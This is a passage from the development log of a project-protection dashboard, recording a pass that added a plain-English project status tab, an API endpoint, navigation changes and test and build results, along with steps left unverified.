3001–3009            → http=000 (3008 held a leftover `next start -p 3008`, PID 21036, stopped)
```


---

## Pass 6.4 — Project Status Tab & Plain-English Telemetry

Rotated out of `HANDOFF.md` §7 and `STATUS.md` §2 in Pass 8b, when the unified `wonderguard` CLI and
`doctor` landed and the project-status contracts this pass recorded were re-read. Text below is
verbatim as it stood before the rotation.

Objective: one place that answers "do I need to run Protect My Project again?", in everyday words, plus a
sweep of the four existing tabs so jargon no longer leads.

Delivered:
- `src/lib/project/project-status.ts`: `getProjectsProtectionStatus({ baseParentDir, centralRoot, homeDir,
  psProfilePaths })`, returning `hookStatus`, `hasAgentGuard`, `lastScanAt`, `lastScanSummary`,
  `packageJsonChangedSinceScan`, `protectionLevel`, `statusHeadline` and `rerunAdvice`.
- `src/lib/dashboard/plain-english.ts`: client-safe `formatProjectScanTime` (UTC) and
  `describeProjectScan`.
- `GET /api/project/status` + `handleProjectStatus`: loopback only, `no-store`, no client-supplied root.
- `/status`: `ProjectStatusView` with the terminal-guard card and per-project Protect/Refresh cards.
- `PrimaryNav`: Overview, Project Status, App Packages, Passwords & Secrets, Self-Test, with
  `aria-current="page"`; wraps instead of scrolling so 375 px never overflows.
- `views.tsx`: `/` reduced to two sections (Quick Protect; Your Safety Summary).
- `DEFAULT_UI_PORT` `3010`; launcher, Playwright config, CLI help and test origins follow.

Gate evidence:

```text
npm test             → 205 passed (14 files)
npx tsc --noEmit     → TSC_EXIT=0
npm run lint         → LINT_EXIT=0
npm run build        → BUILD_EXIT=0 (ƒ /api/project/status, ƒ /status)
npx playwright test  → 40 passed (17.1s) on http://127.0.0.1:3010
ZERO_INLINE_HEX_CONFIRMED · PUBLIC_LOWERCASE_CONFIRMED · RUNTIME_REMOVED=yes
find . -maxdepth 3 -name ".tmp-*" → no output
3001–3010            → http=000
```

Not verified at the time: the Protect/Refresh buttons were rendered and asserted, never clicked, because
a click runs a live audit and rewrites real project folders. The install path is covered by unit tests
with injected temporary homes.

Condensed record from `STATUS.md` §2, verbatim:

Delivered: `getProjectsProtectionStatus` (hook generation, `AGENTS.md` rule, scan age, `package.json`
drift), `GET /api/project/status`, `/status` per-project cards with Protect/Refresh, five-tab
plain-English navigation, and a revamp of `/`, `/supply-chain`, `/secrets` and `/benchmark` so everyday
language leads and every rule id, weight, score and digest remains available. `DEFAULT_UI_PORT` `3010`.

Gate: 205 unit tests, 40 E2E on `127.0.0.1:3010`, `tsc` / lint / build exit `0`, zero inline hex, zero
overflow at both viewports. Not verified then: the Protect/Refresh buttons were never clicked in E2E,
because a click runs a live audit against real project folders.
